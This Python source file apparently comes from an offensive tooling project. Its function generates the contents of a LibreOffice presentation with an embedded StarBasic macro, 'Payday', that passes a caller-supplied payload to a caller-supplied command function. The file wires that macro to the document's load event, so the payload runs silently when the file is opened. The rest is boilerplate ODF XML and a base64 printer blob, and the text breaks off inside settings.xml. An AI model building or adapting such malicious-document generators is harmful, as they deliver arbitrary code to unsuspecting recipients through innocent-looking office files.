import os
import os.path as osp


def macro_generate(workdir: str, vbacall: str, payload: str) -> str:
    # Basic folder
    basic_dir = osp.join(workdir, "Basic")
    os.mkdir(basic_dir)

    with open(osp.join(basic_dir, "script-lc.xml"), "w") as f:
        f.write("""<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE library:libraries PUBLIC "-//OpenOffice.org//DTD OfficeDocument 1.0//EN" "libraries.dtd">
<library:libraries xmlns:library="http://openoffice.org/2000/library" xmlns:xlink="http://www.w3.org/1999/xlink">
 <library:library library:name="Standard" library:link="false"/>
</library:libraries>""")

    standard_subdir = osp.join(basic_dir, "Standard")
    os.mkdir(standard_subdir)

    with open(osp.join(standard_subdir, "Module1.xml"), "w") as f:
        f.write(f"""<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE script:module PUBLIC "-//OpenOffice.org//DTD OfficeDocument 1.0//EN" "module.dtd">
<script:module xmlns:script="http://openoffice.org/2000/script" script:name="Module1" script:language="StarBasic" script:moduleType="normal">REM  *****  BASIC  *****

Sub Payday
{vbacall}(&quot;{payload}&quot;, 0)
End Sub
</script:module>""")

    with open(osp.join(standard_subdir, "script-lb.xml"), "w") as f:
        f.write("""<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE library:library PUBLIC "-//OpenOffice.org//DTD OfficeDocument 1.0//EN" "library.dtd">
<library:library xmlns:library="http://openoffice.org/2000/library" library:name="Standard" library:readonly="false" library:passwordprotected="false">
 <library:element library:name="Module1"/>
</library:library>""")

    ## END of basic

    # Configurations2
    conf2_dir = osp.join(workdir, "Configurations2")
    os.mkdir(conf2_dir)

    for x in [
        "accelerator",
        "floater",
        "images",
        "menubar",
        "popupmenu",
        "progressbar",
        "statusbar",
        "toolbar",
        "toolpanel",
    ]:
        os.mkdir(osp.join(conf2_dir, x))
    os.mkdir(osp.join(conf2_dir, "images", "Bitmaps"))
    # END configurations2

    # Content.xml

    content_xml = """<?xml version="1.0" encoding="UTF-8"?>
<office:document-content \
xmlns:meta="urn:oasis:names:tc:opendocument:xmlns:meta:1.0" \
xmlns:office="urn:oasis:names:tc:opendocument:xmlns:office:1.0" \
xmlns:fo="urn:oasis:names:tc:opendocument:xmlns:xsl-fo-compatible:1.0" \
xmlns:ooo="http://openoffice.org/2004/office" \
xmlns:xlink="http://www.w3.org/1999/xlink" \
xmlns:dc="http://purl.org/dc/elements/1.1/" \
xmlns:style="urn:oasis:names:tc:opendocument:xmlns:style:1.0" \
xmlns:text="urn:oasis:names:tc:opendocument:xmlns:text:1.0" \
xmlns:draw="urn:oasis:names:tc:opendocument:xmlns:drawing:1.0" \
xmlns:dr3d="urn:oasis:names:tc:opendocument:xmlns:dr3d:1.0" \
xmlns:svg="urn:oasis:names:tc:opendocument:xmlns:svg-compatible:1.0" \
xmlns:chart="urn:oasis:names:tc:opendocument:xmlns:chart:1.0" \
xmlns:rpt="http://openoffice.org/2005/report" \
xmlns:table="urn:oasis:names:tc:opendocument:xmlns:table:1.0" \
xmlns:number="urn:oasis:names:tc:opendocument:xmlns:datastyle:1.0" \
xmlns:ooow="http://openoffice.org/2004/writer" \
xmlns:oooc="http://openoffice.org/2004/calc" \
xmlns:of="urn:oasis:names:tc:opendocument:xmlns:of:1.2" \
xmlns:tableooo="http://openoffice.org/2009/table" \
xmlns:calcext="urn:org:documentfoundation:names:experimental:calc:xmlns:calcext:1.0" \
xmlns:drawooo="http://openoffice.org/2010/draw" \
xmlns:loext="urn:org:documentfoundation:names:experimental:office:xmlns:loext:1.0" \
xmlns:field="urn:openoffice:names:experimental:ooo-ms-interop:xmlns:field:1.0" \
xmlns:math="http://www.w3.org/1998/Math/MathML" \
xmlns:form="urn:oasis:names:tc:opendocument:xmlns:form:1.0" \
xmlns:script="urn:oasis:names:tc:opendocument:xmlns:script:1.0" \
xmlns:dom="http://www.w3.org/2001/xml-events" \
xmlns:xforms="http://www.w3.org/2002/xforms" \
xmlns:xsd="http://www.w3.org/2001/XMLSchema" \
xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" \
xmlns:formx="urn:openoffice:names:experimental:ooxml-odf-interop:xmlns:form:1.0" \
xmlns:xhtml="http://www.w3.org/1999/xhtml" \
xmlns:grddl="http://www.w3.org/2003/g/data-view#" \
xmlns:css3t="http://www.w3.org/TR/css3-text/" \
xmlns:presentation="urn:oasis:names:tc:opendocument:xmlns:presentation:1.0" \
xmlns:smil="urn:oasis:names:tc:opendocument:xmlns:smil-compatible:1.0" \
xmlns:anim="urn:oasis:names:tc:opendocument:xmlns:animation:1.0" \
xmlns:officeooo="http://openoffice.org/2009/office" office:version="1.3">\
<office:scripts>\
<office:event-listeners>\
<script:event-listener script:language="ooo:script" script:event-name="dom:load" xlink:href="vnd.sun.star.script:Standard.Module1.Payday?language=Basic&amp;location=document" xlink:type="simple"/>\
</office:event-listeners>\
</office:scripts>\
<office:font-face-decls>\
<style:font-face style:name="Liberation Sans" svg:font-family="&apos;Liberation Sans&apos;" style:font-family-generic="roman" style:font-pitch="variable"/>\
<style:font-face style:name="Liberation Serif" svg:font-family="&apos;Liberation Serif&apos;" style:font-family-generic="roman" style:font-pitch="variable"/>\
<style:font-face style:name="Lucida Sans" svg:font-family="&apos;Lucida Sans&apos;" style:font-family-generic="system" style:font-pitch="variable"/>\
<style:font-face style:name="Microsoft YaHei" svg:font-family="&apos;Microsoft YaHei&apos;" style:font-family-generic="system" style:font-pitch="variable"/>\
<style:font-face style:name="Noto Sans" svg:font-family="&apos;Noto Sans&apos;" style:font-family-generic="roman" style:font-pitch="variable"/>\
<style:font-face style:name="Segoe UI" svg:font-family="&apos;Segoe UI&apos;" style:font-family-generic="system" style:font-pitch="variable"/>\
<style:font-face style:name="Tahoma" svg:font-family="Tahoma" style:font-family-generic="system" style:font-pitch="variable"/>\
</office:font-face-decls>\
<office:automatic-styles>\
<style:style style:name="dp1" style:family="drawing-page">\
<style:drawing-page-properties presentation:background-visible="true" presentation:background-objects-visible="true" presentation:display-footer="true" presentation:display-page-number="false" presentation:display-date-time="true"/>\
</style:style>\
<style:style style:name="dp2" style:family="drawing-page">\
<style:drawing-page-properties presentation:display-header="true" presentation:display-footer="true" presentation:display-page-number="false" presentation:display-date-time="true"/>\
</style:style>\
<style:style style:name="gr1" style:family="graphic">\
<style:graphic-properties style:protect="size"/>\
</style:style>\
<style:style style:name="pr1" style:family="presentation" style:parent-style-name="Predeterminado-title">\
<style:graphic-properties fo:min-height="2.629cm"/>\
<style:paragraph-properties style:writing-mode="lr-tb"/>\
</style:style>\
<style:style style:name="pr2" style:family="presentation" style:parent-style-name="Predeterminado-subtitle">\
<style:graphic-properties draw:fill-color="#ffffff" fo:min-height="9.134cm"/>\
<style:paragraph-properties style:writing-mode="lr-tb"/>\
</style:style>\
<style:style style:name="pr3" style:family="presentation" style:parent-style-name="Predeterminado-notes">\
<style:graphic-properties draw:fill-color="#ffffff" fo:min-height="13.364cm"/>\
<style:paragraph-properties style:writing-mode="lr-tb"/>\
</style:style>\
<style:style style:name="P1" style:family="paragraph">\
<style:paragraph-properties style:writing-mode="lr-tb"/>\
</style:style>\
<style:style style:name="P2" style:family="paragraph">\
<loext:graphic-properties draw:fill-color="#ffffff"/>\
<style:paragraph-properties style:writing-mode="lr-tb"/>\
</style:style>\
</office:automatic-styles>\
<office:body>\
<office:presentation>\
<draw:page draw:name="page1" draw:style-name="dp1" draw:master-page-name="Predeterminado" presentation:presentation-page-layout-name="AL1T0">\
<draw:frame presentation:style-name="pr1" draw:text-style-name="P1" draw:layer="layout" svg:width="25.199cm" svg:height="2.629cm" svg:x="1.4cm" svg:y="0.628cm" presentation:class="title" presentation:placeholder="true">\
<draw:text-box/>\
</draw:frame>\
<draw:frame presentation:style-name="pr2" draw:text-style-name="P2" draw:layer="layout" svg:width="25.199cm" svg:height="9.134cm" svg:x="1.4cm" svg:y="3.685cm" presentation:class="subtitle" presentation:placeholder="true">\
<draw:text-box/>\
</draw:frame>\
<presentation:notes draw:style-name="dp2">\
<draw:page-thumbnail draw:style-name="gr1" draw:layer="layout" svg:width="19.798cm" svg:height="11.136cm" svg:x="0.6cm" svg:y="2.257cm" draw:page-number="1" presentation:class="page"/>\
<draw:frame presentation:style-name="pr3" draw:text-style-name="P2" draw:layer="layout" svg:width="16.799cm" svg:height="13.364cm" svg:x="2.1cm" svg:y="14.107cm" presentation:class="notes" presentation:placeholder="true">\
<draw:text-box/>\
</draw:frame>\
</presentation:notes>\
</draw:page>\
<presentation:settings presentation:mouse-visible="false"/>\
</office:presentation>\
</office:body>\
</office:document-content>"""

    with open(osp.join(workdir, "content.xml"), "w") as f:
        f.write(content_xml)

    # END content.xml

    # META-INF

    meta_inf_dir = osp.join(workdir, "META-INF")
    os.mkdir(meta_inf_dir)

    with open(osp.join(meta_inf_dir, "manifest.xml"), "w") as f:
        f.write("""<?xml version="1.0" encoding="UTF-8"?>
<manifest:manifest xmlns:manifest="urn:oasis:names:tc:opendocument:xmlns:manifest:1.0" manifest:version="1.3" xmlns:loext="urn:org:documentfoundation:names:experimental:office:xmlns:loext:1.0">
 <manifest:file-entry manifest:full-path="/" manifest:version="1.3" manifest:media-type="application/vnd.oasis.opendocument.presentation"/>
 <manifest:file-entry manifest:full-path="Basic/Standard/Module1.xml" manifest:media-type="text/xml"/>
 <manifest:file-entry manifest:full-path="Basic/Standard/script-lb.xml" manifest:media-type="text/xml"/>
 <manifest:file-entry manifest:full-path="Basic/script-lc.xml" manifest:media-type="text/xml"/>
 <manifest:file-entry manifest:full-path="Configurations2/" manifest:media-type="application/vnd.sun.xml.ui.configuration"/>
 <manifest:file-entry manifest:full-path="styles.xml" manifest:media-type="text/xml"/>
 <manifest:file-entry manifest:full-path="content.xml" manifest:media-type="text/xml"/>
 <manifest:file-entry manifest:full-path="Thumbnails/thumbnail.png" manifest:media-type="image/png"/>
 <manifest:file-entry manifest:full-path="settings.xml" manifest:media-type="text/xml"/>
 <manifest:file-entry manifest:full-path="meta.xml" manifest:media-type="text/xml"/>
</manifest:manifest>""")

    # END meta-inf

    # Meta.xml

    meta_xml = """<?xml version="1.0" encoding="UTF-8"?>
<office:document-meta \
xmlns:grddl="http://www.w3.org/2003/g/data-view#" \
xmlns:meta="urn:oasis:names:tc:opendocument:xmlns:meta:1.0" \
xmlns:office="urn:oasis:names:tc:opendocument:xmlns:office:1.0" \
xmlns:ooo="http://openoffice.org/2004/office" \
xmlns:xlink="http://www.w3.org/1999/xlink" \
xmlns:dc="http://purl.org/dc/elements/1.1/" \
xmlns:presentation="urn:oasis:names:tc:opendocument:xmlns:presentation:1.0" \
xmlns:smil="urn:oasis:names:tc:opendocument:xmlns:smil-compatible:1.0" \
xmlns:anim="urn:oasis:names:tc:opendocument:xmlns:animation:1.0" \
xmlns:officeooo="http://openoffice.org/2009/office" office:version="1.3">\
<office:meta>\
<meta:creation-date>2022-06-15T15:48:21.190000000\
</meta:creation-date>\
<dc:date>2022-06-15T15:51:35.627000000\
</dc:date>\
<meta:editing-duration>PT1M52S\
</meta:editing-duration>\
<meta:editing-cycles>2\
</meta:editing-cycles>\
<meta:generator>LibreOffice/7.2.4.1$Windows_X86_64 LibreOffice_project/27d75539669ac387bb498e35313b970b7fe9c4f9\
</meta:generator>\
<meta:document-statistic meta:object-count="25"/>\
</office:meta>\
</office:document-meta>"""

    with open(osp.join(workdir, "meta.xml"), "w") as f:
        f.write(meta_xml)

    # END meta.xml

    # Mimetype

    with open(osp.join(workdir, "mimetype"), "w") as f:
        f.write("application/vnd.oasis.opendocument.presentation")

    # END mimetype

    # Settings.xml
    printer_setup_b64 = "".join(str.splitlines("""\
GRb+/01pY3Jvc29mdCBQcmludCB0byBQREYAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
AAAAAAAAAAAAAAAAAAAAAAAATWljcm9zb2Z0IFByaW50IFRvIFBERgAAAAAAAAAAAAAWAAEANhUA
AAAAAAAEAAhSAAAEdAAAM1ROVwAAAAAKAE0AaQBjAHIAbwBzAG8AZgB0ACAAUAByAGkAbgB0ACAA
dABvACAAUABEAEYAAAAAAAAAAAAAAAAAAAAAAAAAAAABBAMG3ABQFAMvAQABAAkAmgs0CGQAAQAP
AFgCAgABAFgCAwABAEEANAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAEAAAAAAAAAAQAAAAIAAAABAAAA////
/0dJUzQAAAAAAAAAAAAAAABESU5VIgDIACQDLBE/XXt+AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
AAAAAAUAAAAAAAUAAQAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
AAAAAAAAAAEAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAyAAAAFNN
VEoAAAAAEAC4AHsAMAA4ADQARgAwADEARgBBAC0ARQA2ADMANAAtADQARAA3ADcALQA4ADMARQBF
AC0AMAA3ADQAOAAxADcAQwAwADMANQA4ADEAfQAAAFJFU0RMTABVbmlyZXNETEwAUGFwZXJTaXpl
AEE0AE9yaWVudGF0aW9uAFBPUlRSQUlUAFJlc29sdXRpb24AUmVzT3B0aW9uMQBDb2xvck1vZGUA
Q29sb3IAAAAAAAAAAAAAAAAAAAAAAAAsEQAAVjRETQEAAAAAAAAAnApwIhwAAADsAAAAAwAAAPoB
Twg05ndNg+4HSBfANYHQAAAATAAAAAMAAAAACAAAAAAAAAAAAAADAAAAAAgAACoAAAAACAAAAwAA
AEAAAABWAAAAABAAAEQAbwBjAHUAbQBlAG4AdABVAHMAZQByAFAAYQBzAHMAdwBvAHIAZAAAAEQA
bwBjAHUAbQBlAG4AdABPAHcAbgBlAHIAUABhAHMAcwB3AG8AcgBkAAAARABvAGMAdQBtAGUAbgB0
AEMAcgB5AHAAdABTAGUAYwB1AHIAaQB0AHkAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAEgBDT01QQVRfRFVQTEVYX01PREUTAER1cGxl
eE1vZGU6OlVua25vd24="""))
    settings_xml = f"""<?xml version="1.0" encoding="UTF-8"?>
<office:document-settings \
xmlns:office="urn:oasis:names:tc:opendocument:xmlns:office:1.0" \
xmlns:anim="urn:oasis:names:tc:opendocument:xmlns:animation:1.0" \
xmlns:ooo="http://openoffice.org/2004/office" \
xmlns:xlink="http://www.w3.org/1999/xlink" \
xmlns:config="urn:oasis:names:tc:opendocument:xmlns:config:1.0" \
xmlns:officeooo="http://openoffice.org/2009/office" \
xmlns:presentation="urn:oasis:names:tc:opendocument:xmlns:presentation:1.0" \
xmlns:smil="urn:oasis:names:tc:opendocument:xmlns:smil-compatible:1.0" office:version="1.3">\
<office:settings>\
<config:config-item-set config:name="ooo:view-settings">\
<config:config-item config:name="VisibleAreaTop" config:type="int">-1387\
</config:config-item>\
<config:config-item config:name="VisibleAreaLeft" config:type="int">-419\
</config:config-item>\
<config:config-item config:name="VisibleAreaWidth" config:type="int">28878\
</config:config-item>\
<config:config-item config:name="VisibleAreaHeight" config:type="int">18553\
</config:config-item>\
<config:config-item-map-indexed config:name="Views">\
<config:config-item-map-entry>\
<config:config-item config:name="ViewId" config:type="string">view1\
</config:config-item>\
<config:config-item config:name="GridIsVisible" config:type="boolean">false\
</config:config-item>\
<config:config-item config:name="GridIsFront" config:type="boolean">false\
</config:config-item>\
<config:config-item config:name="IsSnapToGrid" config:type="boolean">true\
</config:config-item>\
<config:config-item config:name="IsSnapToPageMargins" config:type="boolean">true\
</config:config-item>\
<config:config-item config:name="IsSnapToSnapLines" config:type="boolean">true\
</config:config-item>\
<config:config-item config:name="IsSnapToObjectFrame" config:type="boolean">true\
</config:config-item>\
<config:config-item config:name="IsSnapToObjectPoints" config:type="boolean">false\
</config:config-item>\
<config:config-item config:name="IsPlusHandlesAlwaysVisible" config:type="boolean">false\
</config:config-item>\
<config:config-item config:name="IsFrameDragSingles" config:type="boolean">true\
</config:config-item>\
<config:config-item config:name="EliminatePolyPointLimitAngle" config:type="int">1500\
</config:config-item>\
<config:config-item config:name="IsEliminatePolyPoints" config:type="boolean">false\
</config:config-item>\
<config:config-item config:name="VisibleLayers" config:type="base64Binary">Hw==\
</config:config-item>\
<config:config-item config:name="PrintableLayers" config:type="base64Binary">Hw==\
</config:config-item>\
<config:config-item config:name="LockedLayers" config:type="base64Binary"/>\
<config:config-item config:name="NoAttribs" config:type="boolean">false\
</config:config-item>\
<config:config-item config:name="NoColors" config:type="boolean">true\
</config:config-item>\
<config:config-item config:name="RulerIsVisible" config:type="boolean">false\
</config:config-item>\
<config:config-item config:name="PageKind" config:type="short">0\
</config:config-item>\
<config:config-item config:name="SelectedPage" config:type="short">0\
</config:config-item>\
<config:config-item config:name="IsLayerMode" config:type="boolean">false\
</config:config-item>\
<config:config-item config:name="IsDoubleClickTextEdit" config:type="boolean">true\
</config:config-item>\
<config:config-item config:name="IsClickChangeRotation" config:type="boolean">true\
</config:config-item>\
<config:config-item config:name="SlidesPerRow" config:type="short">4\
</config:config-item>\
<config:config-item config:name="EditMode" config:type="int">0\
</config:config-item>\
